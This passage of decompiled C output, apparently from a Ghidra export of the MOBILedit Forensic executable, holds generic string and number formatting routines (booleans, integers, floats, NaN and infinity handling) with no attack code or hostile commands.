      if ((byte)(*pcVar2 + 0x9fU) < 0x1a) {
        *pcVar2 = *pcVar2 + -0x20;
      }
    }
  }
  local_90 = param_4;
  if ((*(char *)((longlong)param_4 + 0xd) == '\0') || (*(char *)((longlong)param_4 + 9) != '\0')) {
    local_a8 = local_c4;
    local_c8[0] = 0;
    local_a0 = local_c8;
    local_98 = local_c0;
    local_88 = local_78;
    local_80 = &local_b8;
    FUN_14042ba50(param_1,param_2,local_c0[0],param_4,'\x02',&local_a8);
  }
  else {
    local_a8 = local_c4;
    local_c8[0] = 1;
    local_a0 = local_c8;
    local_98 = local_c0;
    local_88 = local_78;
    local_80 = &local_b8;
    FUN_140438130(&local_a8,param_1,param_2);
  }
  return param_1;
}


/* [VA: 0x140423ef0 | MOBILeditForensic.exe.c:680936] */
undefined8 * FUN_140423ef0(undefined8 *param_1,undefined8 *param_2,undefined8 *param_3)

{
  undefined1 uVar1;
  undefined1 *puVar2;
  undefined1 *puVar3;
  
  puVar2 = (undefined1 *)*param_3;
  puVar3 = puVar2 + param_3[1];
  if (puVar2 == puVar3) {
    *param_1 = param_2;
  }
  else {
    do {
      uVar1 = *puVar2;
      if ((ulonglong)param_2[3] < param_2[2] + 1) {
        (**(code **)*param_2)(param_2);
      }
      puVar2 = puVar2 + 1;
      *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
      param_2[2] = param_2[2] + 1;
    } while (puVar2 != puVar3);
    *param_1 = param_2;
  }
  return param_1;
}


/* [VA: 0x140423f80 | MOBILeditForensic.exe.c:680965] */
undefined8 * FUN_140423f80(undefined8 *param_1,undefined8 *param_2,longlong *param_3,int *param_4)

{
  undefined1 uVar1;
  int iVar2;
  uint uVar3;
  longlong *plVar4;
  undefined4 *puVar5;
  uint *puVar6;
  ulonglong uVar7;
  int iVar8;
  undefined1 *puVar9;
  int iVar10;
  int iVar11;
  undefined1 *puVar12;
  ulonglong uVar13;
  byte *pbVar14;
  longlong local_68;
  longlong lStack_60;
  byte *local_58;
  byte *local_50;
  byte *local_48;
  longlong local_40;
  uint local_38 [2];
  undefined1 local_30;
  
  iVar2 = param_4[1];
  if ((iVar2 < 0) && (*param_4 < 1)) {
    puVar12 = (undefined1 *)*param_3;
    puVar9 = puVar12 + param_3[1];
    for (; puVar12 != puVar9; puVar12 = puVar12 + 1) {
      uVar1 = *puVar12;
      if ((ulonglong)param_2[3] < param_2[2] + 1) {
        (**(code **)*param_2)(param_2);
      }
      *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
      param_2[2] = param_2[2] + 1;
    }
    *param_1 = param_2;
  }
  else {
    local_50 = (byte *)*param_3;
    pbVar14 = local_50 + param_3[1];
    local_40 = 0;
    local_38[0] = 0;
    local_48 = pbVar14;
    if (local_50 != pbVar14) {
      plVar4 = FUN_14043b2c0(&local_68,local_50,pbVar14,local_38);
      local_40 = *plVar4;
    }
    local_30 = 0;
    iVar10 = 0;
    if (local_50 != local_48) {
      iVar8 = 0x7fffffff;
      do {
        puVar6 = &DAT_141cef720;
        if ((iVar10 == iVar2) && (-1 < iVar2)) break;
        if (local_38[0] < 0x25fd) {
          uVar3 = 1;
          do {
            if (local_38[0] < *puVar6) goto LAB_1404240fe;
            uVar3 = uVar3 ^ 3;
            puVar6 = puVar6 + 1;
          } while (puVar6 != (uint *)&DAT_141cefa48);
          uVar3 = 1;
        }
        else {
          puVar5 = &DAT_141cef720;
          uVar13 = 0xca;
          do {
            uVar7 = uVar13 >> 1;
            if ((uint)puVar5[uVar7] <= local_38[0]) {
              puVar5 = puVar5 + uVar7 + 1;
              uVar7 = uVar13 + (-1 - uVar7);
            }
            uVar13 = uVar7;
          } while (0 < (longlong)uVar7);
          uVar3 = ((uint)((longlong)(puVar5 + -0x5073bdc8) >> 2) & 1) + 1;
        }
LAB_1404240fe:
        if ((int)(0x7fffffff - uVar3) < iVar10) {
          if (iVar2 < 0) goto LAB_14042413e;
          break;
        }
        iVar11 = iVar10 + uVar3;
        if (((iVar2 < iVar11) && (-1 < iVar2)) ||
           (FUN_140437a80((longlong *)&local_50), iVar10 = iVar11, local_50 == local_48)) break;
      } while( true );
    }
    iVar8 = iVar10;
    pbVar14 = local_50;
LAB_14042413e:
    local_68 = *param_3;
    lStack_60 = param_3[1];
    local_58 = pbVar14;
    FUN_14042c740(param_1,param_2,iVar8,param_4,'\x01',&local_68);
  }
  return param_1;
}


/* [VA: 0x140424190 | MOBILeditForensic.exe.c:681067] */
undefined8 * FUN_140424190(undefined8 *param_1,undefined8 *param_2,char param_3)

{
  char cVar1;
  char *pcVar2;
  
  pcVar2 = "false";
  if (param_3 != '\0') {
    pcVar2 = "true";
  }
  if (*pcVar2 == '\0') {
    *param_1 = param_2;
    return param_1;
  }
  do {
    cVar1 = *pcVar2;
    pcVar2 = pcVar2 + 1;
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      (**(code **)*param_2)(param_2);
    }
    *(char *)(param_2[2] + param_2[1]) = cVar1;
    param_2[2] = param_2[2] + 1;
  } while (*pcVar2 != '\0');
  *param_1 = param_2;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140424240 | MOBILeditForensic.exe.c:681098] */
longlong *
FUN_140424240(longlong *param_1,undefined8 *param_2,byte param_3,int *param_4,longlong param_5)

{
  void *pvVar1;
  bool bVar2;
  bool bVar3;
  _Locimp *p_Var4;
  undefined8 *puVar5;
  void *pvVar6;
  facet *pfVar7;
  undefined1 auStackY_e8 [32];
  facet *local_a8;
  _Locimp *p_Stack_a0;
  int local_98;
  facet local_88;
  undefined7 uStack_87;
  undefined8 local_78;
  ulonglong uStack_70;
  facet *local_68 [3];
  ulonglong local_50;
  ulonglong local_48;
  
  local_48 = DAT_143526600 ^ (ulonglong)auStackY_e8;
  if (((char)param_4[2] == '\0') || ((char)param_4[2] == 's')) {
    if ((char)param_4[3] == '\0') {
      local_a8 = (facet *)0x141902b48;
      if (param_3 != 0) {
        local_a8 = (facet *)&DAT_141902b50;
      }
      p_Stack_a0 = (_Locimp *)0xffffffffffffffff;
      do {
        p_Stack_a0 = (_Locimp *)((longlong)p_Stack_a0 + 1);
      } while (local_a8[(longlong)p_Stack_a0] != (facet)0x0);
      FUN_140423f80(param_1,param_2,(longlong *)&local_a8,param_4);
    }
    else {
      *(undefined1 *)(param_4 + 3) = 0;
      if (param_5 == 0) {
        p_Var4 = std::locale::_Init(true);
        p_Stack_a0 = p_Var4;
      }
      else {
        p_Var4 = *(_Locimp **)(param_5 + 8);
        p_Stack_a0 = p_Var4;
        (**(code **)(*(longlong *)p_Var4 + 8))(p_Var4);
      }
      local_a8 = FUN_1404336d0((longlong)&local_a8);
      if ((p_Var4 != (_Locimp *)0x0) &&
         (puVar5 = (undefined8 *)(**(code **)(*(longlong *)p_Var4 + 0x10))(p_Var4),
         puVar5 != (undefined8 *)0x0)) {
        (**(code **)*puVar5)(puVar5,1);
      }
      if (param_3 == 0) {
        (**(code **)(*(longlong *)local_a8 + 0x30))(local_a8,&local_88);
        bVar3 = false;
        bVar2 = true;
        local_a8 = &local_88;
        if (0xf < uStack_70) {
          local_a8 = (facet *)CONCAT71(uStack_87,local_88);
        }
      }
      else {
        (**(code **)(*(longlong *)local_a8 + 0x38))(local_a8,local_68);
        bVar3 = true;
        bVar2 = false;
        local_a8 = (facet *)local_68;
        if (0xf < local_50) {
          local_a8 = local_68[0];
        }
      }
      FUN_140423f80(param_1,param_2,(longlong *)&local_a8,param_4);
      if (bVar2) {
        if (0xf < uStack_70) {
          pvVar1 = (void *)CONCAT71(uStack_87,local_88);
          pvVar6 = pvVar1;
          if ((0xfff < uStack_70 + 1) &&
             (pvVar6 = *(void **)((longlong)pvVar1 + -8),
             0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar6)))) {
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          thunk_FUN_140e3676c(pvVar6);
        }
        local_78 = 0;
        uStack_70 = 0xf;
        local_88 = (facet)0x0;
      }
      if ((bVar3) && (0xf < local_50)) {
        pfVar7 = local_68[0];
        if ((0xfff < local_50 + 1) &&
           (pfVar7 = *(facet **)(local_68[0] + -8),
           (facet *)0x1f < local_68[0] + (-8 - (longlong)pfVar7))) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        thunk_FUN_140e3676c(pfVar7);
      }
    }
  }
  else {
    local_a8 = *(facet **)param_4;
    p_Stack_a0 = *(_Locimp **)(param_4 + 2);
    local_98 = param_4[4];
    FUN_14042c900(param_1,param_2,param_3,(int *)&local_a8,param_5);
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x1404244c0 | MOBILeditForensic.exe.c:681211] */
undefined8 * FUN_1404244c0(undefined8 *param_1,undefined8 *param_2,uint param_3)

{
  undefined1 uVar1;
  ulonglong uVar2;
  undefined1 *puVar3;
  size_t _Size;
  undefined1 *puVar4;
  ulonglong uVar5;
  ulonglong *_Src;
  undefined1 auStack_78 [32];
  undefined1 local_58 [24];
  undefined1 local_40 [31];
  undefined1 local_21;
  ulonglong local_20;
  
  local_20 = DAT_143526600 ^ (ulonglong)auStack_78;
  puVar3 = local_58;
  if ((int)param_3 < 0) {
    local_58[0] = 0x2d;
    puVar3 = local_58 + 1;
  }
  _Src = &local_20;
  uVar5 = (ulonglong)-param_3;
  if (-1 < (int)param_3) {
    uVar5 = (ulonglong)param_3;
  }
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar2 = uVar5 / 10;
    *(char *)_Src = (char)uVar5 + (char)uVar2 * -10 + '0';
    uVar5 = uVar2;
  } while ((int)uVar2 != 0);
  _Size = (longlong)&local_20 - (longlong)_Src;
  if ((longlong)(local_40 + -(longlong)puVar3) < (longlong)_Size) {
    puVar3 = local_40;
    puVar4 = local_58;
  }
  else {
    memcpy(puVar3,_Src,_Size);
    puVar3 = puVar3 + _Size;
    puVar4 = local_58;
    if (local_58 == puVar3) goto LAB_1404245c1;
  }
  do {
    uVar1 = *puVar4;
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      (**(code **)*param_2)(param_2);
    }
    puVar4 = puVar4 + 1;
    *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
    param_2[2] = param_2[2] + 1;
  } while (puVar4 != puVar3);
LAB_1404245c1:
  *param_1 = param_2;
  return param_1;
}


/* [VA: 0x1404245f0 | MOBILeditForensic.exe.c:681271] */
longlong *
FUN_1404245f0(longlong *param_1,undefined8 *param_2,uint param_3,undefined8 *param_4,
             longlong param_5)

{
  undefined8 local_28;
  undefined8 uStack_20;
  undefined4 local_18;
  
  local_18 = *(undefined4 *)(param_4 + 2);
  local_28 = *param_4;
  uStack_20 = param_4[1];
  FUN_14042cdb0(param_1,param_2,param_3,(int *)&local_28,param_5);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140424630 | MOBILeditForensic.exe.c:681291] */
undefined8 * FUN_140424630(undefined8 *param_1,undefined8 *param_2,ulonglong param_3)

{
  undefined1 uVar1;
  ulonglong uVar2;
  undefined1 *puVar3;
  size_t _Size;
  undefined1 *puVar4;
  ulonglong *_Src;
  undefined1 auStack_78 [32];
  undefined1 local_58 [24];
  undefined1 local_40 [31];
  undefined1 local_21;
  ulonglong local_20;
  
  local_20 = DAT_143526600 ^ (ulonglong)auStack_78;
  _Src = &local_20;
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar2 = (param_3 & 0xffffffff) / 10;
    *(char *)_Src = (char)param_3 + (char)uVar2 * -10 + '0';
    param_3 = uVar2;
  } while ((int)uVar2 != 0);
  _Size = (longlong)&local_20 - (longlong)_Src;
  if ((longlong)_Size < 0x19) {
    memcpy(local_58,_Src,_Size);
    puVar3 = local_58 + _Size;
    if (local_58 == puVar3) goto LAB_140424719;
  }
  else {
    puVar3 = local_40;
  }
  puVar4 = local_58;
  do {
    uVar1 = *puVar4;
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      (**(code **)*param_2)(param_2);
    }
    puVar4 = puVar4 + 1;
    *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
    param_2[2] = param_2[2] + 1;
  } while (puVar4 != puVar3);
LAB_140424719:
  *param_1 = param_2;
  return param_1;
}


/* [VA: 0x140424740 | MOBILeditForensic.exe.c:681340] */
longlong *
FUN_140424740(longlong *param_1,undefined8 *param_2,uint param_3,undefined8 *param_4,
             longlong param_5)

{
  undefined8 local_28;
  undefined8 uStack_20;
  undefined4 local_18;
  
  local_18 = *(undefined4 *)(param_4 + 2);
  local_28 = *param_4;
  uStack_20 = param_4[1];
  FUN_14042d260(param_1,param_2,param_3,(int *)&local_28,param_5);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140424780 | MOBILeditForensic.exe.c:681360] */
undefined8 * FUN_140424780(undefined8 *param_1,undefined8 *param_2,float param_3)

{
  char cVar1;
  int iVar2;
  longlong *plVar3;
  char *pcVar4;
  char *pcVar5;
  undefined1 auStack_78 [32];
  longlong local_58 [2];
  char local_48 [24];
  ulonglong local_30 [3];
  
  local_30[0] = DAT_143526600 ^ (ulonglong)auStack_78;
  if (NAN(param_3)) {
    iVar2 = _fdsign(param_3);
    pcVar5 = local_48;
    if (iVar2 != 0) {
      local_48[0] = '-';
      pcVar5 = local_48 + 1;
    }
    pcVar5[0] = 'n';
    pcVar5[1] = 'a';
    pcVar4 = pcVar5 + 3;
    pcVar5[2] = 'n';
    if (pcVar4 != local_48) goto LAB_140424811;
  }
  plVar3 = FUN_140447510(local_58,local_48,(char *)local_30,(uint)param_3);
  pcVar4 = (char *)*plVar3;
LAB_140424811:
  for (pcVar5 = local_48; pcVar5 != pcVar4; pcVar5 = pcVar5 + 1) {
    cVar1 = *pcVar5;
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      (**(code **)*param_2)(param_2);
    }
    *(char *)(param_2[2] + param_2[1]) = cVar1;
    param_2[2] = param_2[2] + 1;
  }
  *param_1 = param_2;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140424890 | MOBILeditForensic.exe.c:681406] */
longlong *
FUN_140424890(longlong *param_1,undefined8 *param_2,float param_3,int *param_4,longlong param_5)

{
  char cVar1;
  bool bVar2;
  char *pcVar3;
  char *pcVar4;
  bool bVar5;
  int iVar6;
  float fVar7;
  longlong *plVar8;
  longlong *extraout_RAX;
  _Locimp *p_Var9;
  facet *pfVar10;
  undefined8 *puVar11;
  char *pcVar12;
  longlong lVar13;
  uint uVar14;
  char *pcVar15;
  size_t _Size;
  char cVar16;
  int iVar17;
  ulonglong uVar18;
  ulonglong uVar19;
  char *pcVar20;
  int iVar21;
  bool bVar22;
  undefined4 uVar23;
  undefined4 uVar24;
  undefined1 auStackY_728 [32];
  char local_6f8;
  char local_6f7;
  char local_6f6;
  char local_6f5;
  char local_6f4 [4];
  int local_6f0;
  int local_6ec;
  undefined8 local_6e8;
  undefined8 uStack_6e0;
  int local_6d8;
  int local_6d4;
  uint local_6d0;
  char *local_6c8;
  char *local_6c0;
  undefined8 local_6b8;
  undefined4 uStack_6b0;
  undefined4 uStack_6ac;
  char *local_6a8;
  char *local_6a0;
  longlong *local_698;
  char *local_688;
  char *local_680;
  char *local_678;
  int *local_670;
  int *local_668;
  longlong *local_660;
  char **local_658;
  char **local_650;
  undefined8 *local_648;
  int *local_640;
  char **local_638;
  undefined8 *local_630;
  char *local_628;
  char **local_620;
  int *local_618;
  undefined8 local_608;
  undefined8 uStack_600;
  longlong local_5f8;
  ulonglong uStack_5f0;
  uint local_5e8;
  undefined4 uStack_5e4;
  undefined4 uStack_5e0;
  undefined4 uStack_5dc;
  longlong local_5d8;
  ulonglong uStack_5d0;
  char local_5c8;
  char acStack_5c7 [1384];
  char local_5f [7];
  ulonglong local_58;
  
  local_58 = DAT_143526600 ^ (ulonglong)auStackY_728;
  iVar17 = 0;
  local_6f7 = *(char *)((longlong)param_4 + 10);
  if (local_6f7 == '\0') {
    local_6f7 = '\x02';
  }
  bVar5 = false;
  bVar2 = false;
  _Size = 3;
  iVar21 = 3;
  local_6f8 = 'e';
  local_6d0 = param_4[1];
  bVar22 = false;
  switch((char)param_4[2]) {
  case 'A':
    bVar5 = true;
  case 'a':
    bVar2 = bVar5;
    iVar21 = 4;
    local_6f8 = 'p';
    break;
  default:
    bVar22 = true;
    iVar21 = 3;
    break;
  case 'E':
    bVar5 = true;
  case 'e':
    bVar2 = bVar5;
    if (local_6d0 == 0xffffffff) {
      local_6d0 = 6;
    }
    iVar21 = 1;
    break;
  case 'F':
    bVar5 = true;
  case 'f':
    bVar2 = bVar5;
    if (local_6d0 == 0xffffffff) {
      local_6d0 = 6;
    }
    iVar21 = 2;
    break;
  case 'G':
    bVar5 = true;
  case 'g':
    bVar2 = bVar5;
    if (local_6d0 == 0xffffffff) {
      local_6d0 = 6;
    }
  }
  iVar6 = local_6d0 - 0x432;
  local_6d8 = 0;
  if (0x432 < (int)local_6d0) {
    local_6d0 = 0x432;
    local_6d8 = iVar6;
  }
  local_698 = param_1;
  iVar6 = _fdsign(param_3);
  local_6f5 = iVar6 != 0;
  if (NAN(param_3)) {
    local_6b8 = acStack_5c7;
    if (iVar6 == 0) {
      local_6b8 = &local_5c8;
    }
    local_6b8[0] = 'n';
    local_6b8[1] = 'a';
    local_6b8[2] = 'n';
    local_6b8 = local_6b8 + 3;
  }
  else {
    if (local_6d0 == 0xffffffff) {
      if (!bVar22) {
        pcVar12 = &local_5c8;
        fVar7 = param_3;
        if ((int)param_3 < 0) {
          local_5c8 = '-';
          pcVar12 = acStack_5c7;
          fVar7 = ABS(param_3);
        }
        if (((uint)fVar7 & 0x7f800000) == 0x7f800000) {
          uVar14 = (uint)fVar7 & 0x7fffff;
          if (uVar14 == 0) {
            pcVar15 = "inf";
          }
          else {
            if (((int)param_3 < 0) && (uVar14 == 0x400000)) goto LAB_140424b19;
            if (uVar14 >> 0x16 == 0) goto LAB_140424b36;
            pcVar15 = "nan";
          }
          goto LAB_140424b42;
        }
        if (iVar21 == 4) {
          FUN_1404234a0(&local_6e8,pcVar12,local_5f,(uint)fVar7);
        }
        else {
          FUN_1404237f0(&local_6e8,pcVar12,local_5f,(uint)fVar7,iVar21);
        }
        goto LAB_140424c44;
      }
      plVar8 = FUN_140447510(&local_6e8,&local_5c8,local_5f,(uint)param_3);
      uVar23 = (int)*plVar8;
      uVar24 = *(undefined4 *)((longlong)plVar8 + 4);
      uStack_6b0 = (int)plVar8[1];
      uStack_6ac = *(undefined4 *)((longlong)plVar8 + 0xc);
    }
    else {
      pcVar12 = &local_5c8;
      fVar7 = param_3;
      if ((int)param_3 < 0) {
        local_5c8 = '-';
        pcVar12 = acStack_5c7;
        fVar7 = ABS(param_3);
      }
      if (((uint)fVar7 & 0x7f800000) == 0x7f800000) {
        uVar14 = (uint)fVar7 & 0x7fffff;
        if (uVar14 == 0) {
          pcVar15 = "inf";
        }
        else if (((int)param_3 < 0) && (uVar14 == 0x400000)) {
LAB_140424b19:
          pcVar15 = "nan(ind)";
          _Size = 8;
        }
        else if (uVar14 >> 0x16 == 0) {
LAB_140424b36:
          pcVar15 = "nan(snan)";
          _Size = 9;
        }
        else {
          pcVar15 = "nan";
        }
LAB_140424b42:
        if ((longlong)(local_5f + -(longlong)pcVar12) < (longlong)_Size) {
LAB_140424c30:
          local_6e8 = local_5f;
          uStack_6e0 = (_Locimp *)CONCAT44(uStack_6e0._4_4_,0x84);
        }
        else {
          memcpy(pcVar12,pcVar15,_Size);
          local_6e8 = pcVar12 + _Size;
          uStack_6e0 = (_Locimp *)((ulonglong)uStack_6e0 & 0xffffffff00000000);
        }
      }
      else {
        if (iVar21 != 1) {
          if (iVar21 == 2) {
            if ((int)local_6d0 < 0) {
              uVar14 = 6;
            }
            else {
              uVar14 = local_6d0;
              if (999999999 < (int)local_6d0) goto LAB_140424c30;
            }
            FUN_14042e500((undefined8 *)&local_5e8,pcVar12,local_5f,(ulonglong)(double)fVar7,uVar14)
            ;
            local_6e8 = (char *)*extraout_RAX;
            uStack_6e0 = (_Locimp *)CONCAT44(uStack_6e0._4_4_,(int)extraout_RAX[1]);
          }
          else if (iVar21 == 3) {
            FUN_1404229e0(&local_6e8,pcVar12,local_5f,fVar7,local_6d0);
          }
          else {
            FUN_140423010(&local_6e8,pcVar12,local_5f,(uint)fVar7,local_6d0);
          }
          goto LAB_140424c44;
        }
        if ((int)local_6d0 < 0) {
          uVar14 = 6;
        }
        else {
          uVar14 = local_6d0;
          if (999999999 < (int)local_6d0) goto LAB_140424c30;
        }
        FUN_14043f020(&local_6e8,pcVar12,local_5f,(ulonglong)(double)fVar7,uVar14);
      }
LAB_140424c44:
      uVar23 = (undefined4)local_6e8;
      uVar24 = local_6e8._4_4_;
      uStack_6b0 = (undefined4)uStack_6e0;
      uStack_6ac = uStack_6e0._4_4_;
    }
    local_6b8 = (char *)CONCAT44(uVar24,uVar23);
  }
  local_6c8 = &local_5c8;
  local_6f0 = (int)local_6b8 - (int)local_6c8;
  cVar16 = '\0';
  if (local_6f5 == '\0') {
    if (local_6f7 != '\x02') {
      local_6f0 = local_6f0 + 1;
    }
  }
  else {
    local_6c8 = acStack_5c7;
  }
  pcVar12 = local_6c8;
  if (bVar2) {
    for (; pcVar12 != local_6b8; pcVar12 = pcVar12 + 1) {
      cVar1 = *pcVar12;
      if (('`' < cVar1) && (cVar1 < '{')) {
        *pcVar12 = cVar1 + -0x20;
      }
    }
    local_6f8 = local_6f8 + -0x20;
  }
  bVar22 = ((uint)param_3 & 0x7f800000) == 0x7f800000;
  local_6f6 = '\0';
  local_6ec = 0;
  local_6d4 = 0;
  uStack_600 = 0;
  local_5f8 = 0;
  uStack_5f0 = 0xf;
  local_608 = (char *)0x0;
  iVar6 = 0;
  local_6c0 = local_6b8;
  local_6a8 = local_6b8;
  local_6a0 = local_6b8;
  if (!bVar22) {
    pcVar12 = local_6c8;
    pcVar15 = local_6b8;
    pcVar3 = local_6b8;
    if ((*(char *)((longlong)param_4 + 0xb) != '\0') || ((char)param_4[3] != '\0')) {
      for (; pcVar12 < local_6b8; pcVar12 = pcVar12 + 1) {
        pcVar20 = pcVar12;
        pcVar4 = pcVar12;
        if ((*pcVar12 != '.') && (pcVar20 = pcVar3, pcVar4 = local_6a0, *pcVar12 == local_6f8)) {
          pcVar15 = pcVar12;
          local_6c0 = pcVar12;
        }
        local_6a0 = pcVar4;
        pcVar3 = pcVar20;
      }
      local_6a8 = pcVar3;
      if (pcVar15 < pcVar3) {
        local_6a8 = pcVar15;
      }
      if ((*(char *)((longlong)param_4 + 0xb) != '\0') && (pcVar3 == local_6b8)) {
        local_6f0 = local_6f0 + 1;
        cVar16 = '\x01';
        local_6f6 = '\x01';
      }
      if ((char)param_4[3] != '\0') {
        if (param_5 == 0) {
          p_Var9 = std::locale::_Init(true);
          uStack_6e0 = p_Var9;
        }
        else {
          p_Var9 = *(_Locimp **)(param_5 + 8);
          uStack_6e0 = p_Var9;
          (**(code **)(*(longlong *)p_Var9 + 8))(p_Var9);
        }
        pfVar10 = FUN_1404336d0((longlong)&local_6e8);
        (**(code **)(*(longlong *)pfVar10 + 0x28))(pfVar10,&local_5e8);
        if (0xf < uStack_5f0) {
          pcVar12 = local_608;
          if ((0xfff < uStack_5f0 + 1) &&
             (pcVar12 = *(char **)(local_608 + -8),
             (char *)0x1f < local_608 + (-8 - (longlong)pcVar12))) {
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          thunk_FUN_140e3676c(pcVar12);
        }
        local_608 = (char *)CONCAT44(uStack_5e4,local_5e8);
        uStack_600 = CONCAT44(uStack_5dc,uStack_5e0);
        local_5f8 = local_5d8;
        uStack_5f0 = uStack_5d0;
        local_5d8 = 0;
        uStack_5d0 = 0xf;
        local_5e8 = local_5e8 & 0xffffff00;
        if ((p_Var9 != (_Locimp *)0x0) &&
           (puVar11 = (undefined8 *)(**(code **)(*(longlong *)p_Var9 + 0x10))(p_Var9),
           puVar11 != (undefined8 *)0x0)) {
          (**(code **)*puVar11)(puVar11,1);
        }
        pcVar12 = (char *)&local_608;
        if (0xf < uStack_5f0) {
          pcVar12 = local_608;
        }
        uVar18 = (longlong)local_6a8 - (longlong)local_6c8;
        if ((local_5f8 != 0) && (uVar19 = (ulonglong)*pcVar12, uVar19 < uVar18)) {
          pcVar15 = pcVar12 + local_5f8;
          do {
            uVar18 = uVar18 - (longlong)(char)uVar19;
            iVar17 = iVar17 + 1;
            if (pcVar12 + 1 != pcVar15) {
              pcVar12 = pcVar12 + 1;
            }
            uVar19 = (ulonglong)*pcVar12;
          } while (uVar19 < uVar18);
        }
        local_6f0 = local_6f0 + iVar17;
        pcVar15 = local_6c0;
        cVar16 = local_6f6;
        local_6d4 = iVar17;
      }
    }
    if (iVar21 == 1) {
LAB_140424f75:
      if (((local_6d8 != 0) && (*(char *)((longlong)param_4 + 0xb) == '\0')) &&
         ((char)param_4[3] == '\0')) {
        do {
          pcVar15 = pcVar15 + -1;
          local_6c0 = pcVar15;
        } while (*pcVar15 != local_6f8);
      }
    }
    else if (iVar21 != 2) {
      if (iVar21 == 3) {
        iVar6 = local_6ec;
        if ((*(char *)((longlong)param_4 + 0xb) != '\0') &&
           (((char)param_4[2] == 'g' || ((char)param_4[2] == 'G')))) {
          iVar17 = (int)pcVar15 - (int)local_6c8;
          if (cVar16 == '\0') {
            iVar17 = iVar17 + -1;
          }
          iVar6 = (local_6d8 - iVar17) + local_6d0;
          local_6ec = iVar6;
          if (((pcVar15 == local_6b8) && (ABS(param_3) < 1.0)) &&
             (pcVar12 = local_6c8, param_3 != 0.0)) {
            for (; pcVar12 < local_6b8; pcVar12 = pcVar12 + 1) {
              if (*pcVar12 == '0') {
                iVar6 = iVar6 + 1;
                local_6ec = iVar6;
              }
              else if (*pcVar12 != '.') break;
            }
          }
        }
        goto LAB_140424fac;
      }
      goto LAB_140424f75;
    }
    local_6ec = local_6d8;
    iVar6 = local_6d8;
  }
LAB_140424fac:
  plVar8 = local_698;
  local_6f0 = local_6f0 + iVar6;
  if (((*(char *)((longlong)param_4 + 0xd) == '\0') || (*(char *)((longlong)param_4 + 9) != '\0'))
     || (bVar22)) {
    local_6f4[0] = '\0';
  }
  else {
    local_6f4[0] = '\x01';
  }
  local_688 = &local_6f7;
  local_680 = &local_6f5;
  local_678 = local_6f4;
  local_670 = &local_6f0;
  local_660 = &param_5;
  local_658 = &local_6c8;
  local_650 = &local_6a8;
  local_648 = &local_608;
  local_640 = &local_6d4;
  local_638 = &local_6a0;
  local_630 = &local_6b8;
  local_628 = &local_6f6;
  local_620 = &local_6c0;
  local_618 = &local_6ec;
  local_668 = param_4;
  if (local_6f4[0] == '\0') {
    FUN_14042bbc0(local_698,param_2,local_6f0,param_4,'\x02',&local_688);
    if (uStack_5f0 < 0x10) {
      return plVar8;
    }
    pcVar12 = local_608;
    if (uStack_5f0 + 1 < 0x1000) goto LAB_1404250a3;
    pcVar12 = *(char **)(local_608 + -8);
    lVar13 = (longlong)local_608 - (longlong)pcVar12;
  }
  else {
    FUN_1404382c0(&local_688,local_698,param_2);
    if (uStack_5f0 < 0x10) {
      return plVar8;
    }
    pcVar12 = local_608;
    if (uStack_5f0 + 1 < 0x1000) goto LAB_1404250a3;
    pcVar12 = *(char **)(local_608 + -8);
    lVar13 = (longlong)local_608 - (longlong)pcVar12;
  }
  if (0x1f < lVar13 - 8U) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
LAB_1404250a3:
  thunk_FUN_140e3676c(pcVar12);
  return plVar8;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140425190 | MOBILeditForensic.exe.c:681881] */
undefined8 * FUN_140425190(undefined8 *param_1,undefined8 *param_2,double param_3)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  char *pcVar4;
  undefined1 auStack_88 [32];
  undefined4 local_68;
  undefined4 local_60;
  char *local_58 [2];
  char local_48 [24];
  ulonglong local_30 [3];
  
  local_30[0] = DAT_143526600 ^ (ulonglong)auStack_88;
  if (NAN(param_3)) {
    iVar2 = _dsign(SUB84(param_3,0));
    pcVar4 = local_48;
    if (iVar2 != 0) {
      local_48[0] = '-';
      pcVar4 = local_48 + 1;
    }
    pcVar4[0] = 'n';
    pcVar4[1] = 'a';
    pcVar4[2] = 'n';
    pcVar3 = pcVar4 + 3;
    if (pcVar4 + 3 != local_48) goto LAB_14042522e;
  }
  local_60 = 0;
  local_68 = 0;
  FUN_1404227c0((longlong *)local_58,local_48,(char *)local_30);
  pcVar3 = local_58[0];
LAB_14042522e:
  for (pcVar4 = local_48; pcVar4 != pcVar3; pcVar4 = pcVar4 + 1) {
    cVar1 = *pcVar4;
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      (**(code **)*param_2)(param_2);
    }
    *(char *)(param_2[2] + param_2[1]) = cVar1;
    param_2[2] = param_2[2] + 1;
  }
  *param_1 = param_2;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x1404252b0 | MOBILeditForensic.exe.c:681930] */
longlong *
FUN_1404252b0(longlong *param_1,undefined8 *param_2,double param_3,int *param_4,longlong param_5)

{
  char *pcVar1;
  char cVar2;
  bool bVar3;
  char *pcVar4;
  longlong *plVar5;
  char *pcVar6;
  bool bVar7;
  int iVar8;
  _Locimp *p_Var9;
  facet *pfVar10;
  undefined8 *puVar11;
  longlong lVar12;
  char *pcVar13;
  char cVar14;
  int iVar15;
  int *piVar16;
